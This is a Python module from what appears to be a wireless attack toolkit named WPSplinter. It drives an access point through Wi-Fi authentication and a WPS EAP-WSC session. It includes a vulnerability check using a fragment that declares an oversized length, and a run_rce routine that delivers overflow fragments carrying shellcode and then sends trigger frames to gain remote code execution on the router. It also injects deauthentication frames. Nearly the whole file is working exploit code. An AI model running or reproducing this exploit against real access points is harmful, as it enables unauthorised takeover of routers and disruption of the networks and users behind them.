#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""WPSplinter EAP-WSC state machine (check + RCE delivery)."""

from __future__ import annotations

import time
from dataclasses import dataclass
from typing import Callable, Protocol

from lib.protocols.wlan.deauth import build_deauth
from lib.protocols.wlan.wpsplinter import build_overflow_fragments
from lib.protocols.wlan.wsc_eap import (
    EAP_CODE_REQUEST,
    EAP_TYPE_IDENTITY,
    WPS_FLAG_LF,
    WPS_FLAG_MF,
    WSC_FRAG_ACK,
    WSC_MSG,
    WSC_START,
    build_dot11_eapol_payload,
    build_eap_identity_response,
    build_eap_wsc_fragment,
    build_eapol_start_packet,
    build_open_auth_request,
    build_wps_assoc_request,
    build_wsc_data_frame,
    build_wsc_m1_check_payload,
    frame_addr1,
    frame_addr2,
    parse_assoc_status,
    parse_auth_status,
    parse_eap_from_frame,
)

LogFn = Callable[[str], None]
CheckResult = str  # VULNERABLE | NOT_VULN | WPS_BUSY | ERROR: ...


class WpsplinterIO(Protocol):
    def transact(self, frame: bytes | None, match: Callable[[bytes], bool], timeout: float) -> bytes | None: ...

    def sniff_many(
        self,
        match: Callable[[bytes], bool],
        *,
        timeout: float,
        count: int,
        send_first: bytes | None,
    ) -> list[bytes]: ...

    def inject(self, frames: list[bytes], count: int = 1) -> None: ...


@dataclass
class WpsplinterRunContext:
    bssid: str
    sta: str
    channel: int
    ssid: str = ""
    essid: str = ""


class WpsplinterSession:
    def __init__(
        self,
        io: WpsplinterIO,
        target_profile: WpsplinterTarget,
        *,
        log: LogFn | None = None,
    ) -> None:
        self.io = io
        self.profile = target_profile
        self.log = log or (lambda _m: None)

    def _essid(self, ctx: WpsplinterRunContext) -> str:
        return ctx.essid or ctx.ssid or "wps"

    def _deauth(self, ctx: WpsplinterRunContext) -> None:
        fr = build_deauth(ctx.bssid, ctx.sta, ctx.bssid, reason=3)
        self.io.inject([fr], count=3)

    def _wait_eap(
        self,
        ctx: WpsplinterRunContext,
        send_pkt: bytes | None,
        *,
        timeout: float = 5.0,
        expect_code: int | None = None,
        expect_wsc: int | None = None,
    ):
        my = ctx.sta.lower()
        ap = ctx.bssid.lower()

        def match(frame: bytes) -> bool:
            a1 = frame_addr1(frame)
            a2 = frame_addr2(frame)
            if not a1 or a1.lower() != my:
                return False
            if not a2 or a2.lower() != ap:
                return False
            eap = parse_eap_from_frame(frame)
            if not eap:
                return False
            if expect_code is not None and eap.code != expect_code:
                return False
            if expect_wsc is not None and eap.wsc_opcode != expect_wsc:
                return False
            return True

        raw = self.io.transact(send_pkt, match, timeout=timeout)
        return parse_eap_from_frame(raw) if raw else None

    def _establish_wsc(self, ctx: WpsplinterRunContext) -> dict | None:
        my = ctx.sta.lower()
        ap = ctx.bssid.lower()
        essid = self._essid(ctx)

        auth = build_open_auth_request(ctx.bssid, ctx.sta)

        def auth_ok(frame: bytes) -> bool:
            if parse_auth_status(frame) is None:
                return False
            a1 = frame_addr1(frame)
            a2 = frame_addr2(frame)
            return bool(a1 and a1.lower() == my and a2 and a2.lower() == ap)

        if self.io.transact(auth, auth_ok, timeout=2.0) is None:
            return None
        self.log("Authentication OK")

        assoc = build_wps_assoc_request(ctx.bssid, ctx.sta, essid)

        def assoc_ok(frame: bytes) -> bool:
            status = parse_assoc_status(frame)
            if status is None:
                return False
            return frame_addr1(frame) and frame_addr1(frame).lower() == my

        assoc_reply = self.io.transact(assoc, assoc_ok, timeout=2.0)
        if assoc_reply is None or (parse_assoc_status(assoc_reply) or 1) != 0:
            return None
        self.log("Association OK")

        time.sleep(0.3)
        eapol_start = build_dot11_eapol_payload(
            ctx.bssid, ctx.sta, build_eapol_start_packet(), to_ds=True
        )

        eap_req = None
        for _ in range(5):
            eap_req = self._wait_eap(ctx, eapol_start, timeout=3.0, expect_code=EAP_CODE_REQUEST)
            if eap_req:
                break
            time.sleep(0.5)

        if not eap_req:

            def any_ap(frame: bytes) -> bool:
                a1 = frame_addr1(frame)
                a2 = frame_addr2(frame)
                return bool(
                    (a1 and a1.lower() == my) or (a2 and a2.lower() == ap)
                )

            for raw in self.io.sniff_many(
                any_ap, timeout=5.0, count=10, send_first=eapol_start
            ):
                chk = parse_eap_from_frame(raw)
                if chk and chk.code == EAP_CODE_REQUEST:
                    eap_req = chk
                    break

        if not eap_req:
            self._deauth(ctx)
            return None
        self.log("EAP Identity exchange started")

        last_id = eap_req.eap_id
        deadline = time.time() + 10
        wsc_start = None
        while time.time() < deadline:
            rem = max(0.1, deadline - time.time())
            ident = build_eap_identity_response(last_id)
            eap_pkt = build_wsc_data_frame(ctx.bssid, ctx.sta, ident, to_ds=True)
            eap = self._wait_eap(
                ctx, eap_pkt, timeout=min(2.0, rem), expect_code=EAP_CODE_REQUEST
            )
            if not eap:
                continue
            if eap.wsc_opcode == WSC_START:
                wsc_start = eap
                break
            if eap.eap_type == EAP_TYPE_IDENTITY:
                last_id = eap.eap_id

        if not wsc_start:
            self._deauth(ctx)
            return None
        self.log("WSC session established")
        return {"wsc_start": wsc_start}

    def run_check(self, ctx: WpsplinterRunContext) -> CheckResult:
        session = self._establish_wsc(ctx)
        if not session:
            return "WPS_BUSY"

        wsc_start = session["wsc_start"]
        frag1_payload = build_wsc_m1_check_payload(1024, ctx.sta)
        check_id = wsc_start.eap_id + 1
        frag = build_eap_wsc_fragment(
            identifier=check_id,
            opcode=WSC_MSG,
            flags=WPS_FLAG_MF | WPS_FLAG_LF,
            payload=frag1_payload,
            declared_length=0xFFFF,
        )
        frag_pkt = build_wsc_data_frame(ctx.bssid, ctx.sta, frag, to_ds=True)

        frag_ack = self._wait_eap(
            ctx,
            frag_pkt,
            timeout=5.0,
            expect_code=EAP_CODE_REQUEST,
            expect_wsc=WSC_FRAG_ACK,
        )

        if frag_ack:
            last = build_eap_wsc_fragment(
                identifier=frag_ack.eap_id, opcode=WSC_MSG, flags=0, payload=b"\x00" * 16
            )
            last_pkt = build_wsc_data_frame(ctx.bssid, ctx.sta, last, to_ds=True)
            self._wait_eap(ctx, last_pkt, timeout=1.0)
            self._deauth(ctx)
            return "VULNERABLE"

        eap_any = self._wait_eap(ctx, None, timeout=3.0, expect_code=EAP_CODE_REQUEST)
        self._deauth(ctx)
        if eap_any:
            return "VULNERABLE"
        return "NOT_VULN"

    def run_rce(
        self,
        ctx: WpsplinterRunContext,
        shellcode: bytes,
        *,
        aux_blob: bytes = b"",
        aux_payload_off: int = 0x206,
    ) -> bool | str:
        session = self._establish_wsc(ctx)
        if not session:
            return "wps_busy"

        wsc_start = session["wsc_start"]
        fragments = build_overflow_fragments(
            self.profile,
            shellcode,
            start_eap_id=wsc_start.eap_id,
            aux_blob=aux_blob,
            aux_payload_off=aux_payload_off,
        )
        current_id = wsc_start.eap_id

        for i, (eap_data, desc) in enumerate(fragments):
            eap_data = bytearray(eap_data)
            eap_data[1] = current_id
            eap_data = bytes(eap_data)
            frame = build_wsc_data_frame(ctx.bssid, ctx.sta, eap_data, to_ds=True)
            is_last = i == len(fragments) - 1
            if not is_last:
                ack = self._wait_eap(
                    ctx,
                    frame,
                    timeout=5.0,
                    expect_code=EAP_CODE_REQUEST,
                    expect_wsc=WSC_FRAG_ACK,
                )
                if ack:
                    current_id = ack.eap_id
                else:
                    alt = self._wait_eap(ctx, None, timeout=3.0, expect_code=EAP_CODE_REQUEST)
                    if alt:
                        current_id = alt.eap_id
                    else:
                        self.log("No FRAG_ACK (AP may have crashed)")
                        break
            else:
                self.io.inject([frame], count=1)

        time.sleep(0.5)
        for attempt in range(5):
            trig = build_eap_wsc_fragment(
                identifier=current_id + attempt + 1,
                opcode=WSC_MSG,
                flags=0,
                payload=b"\x00" * 16,
            )
            self.io.inject(
                [build_wsc_data_frame(ctx.bssid, ctx.sta, trig, to_ds=True)], count=1
            )
            time.sleep(0.1)

        reauth = build_open_auth_request(ctx.bssid, ctx.sta)
        my = ctx.sta.lower()
        ap = ctx.bssid.lower()

        def auth_ok(frame: bytes) -> bool:
            if parse_auth_status(frame) is None:
                return False
            a1 = frame_addr1(frame)
            a2 = frame_addr2(frame)
            return bool(a1 and a1.lower() == my and a2 and a2.lower() == ap)

        if self.io.transact(reauth, auth_ok, timeout=2.0) is not None:
            assoc = build_wps_assoc_request(ctx.bssid, ctx.sta, self._essid(ctx))
            self.io.transact(assoc, lambda f: parse_assoc_status(f) is not None, timeout=2.0)

        time.sleep(0.3)
        for attempt in range(5):
            trig = build_eap_wsc_fragment(
                identifier=current_id + attempt + 10,
                opcode=WSC_MSG,
                flags=0,
                payload=b"\x00" * 16,
            )
            self.io.inject(
                [build_wsc_data_frame(ctx.bssid, ctx.sta, trig, to_ds=True)], count=1
            )
            time.sleep(0.1)

        for attempt in range(3):
            ident = build_eap_identity_response(current_id + attempt + 20)
            self.io.inject(
                [build_wsc_data_frame(ctx.bssid, ctx.sta, ident, to_ds=True)], count=1
            )
            time.sleep(0.1)

        return True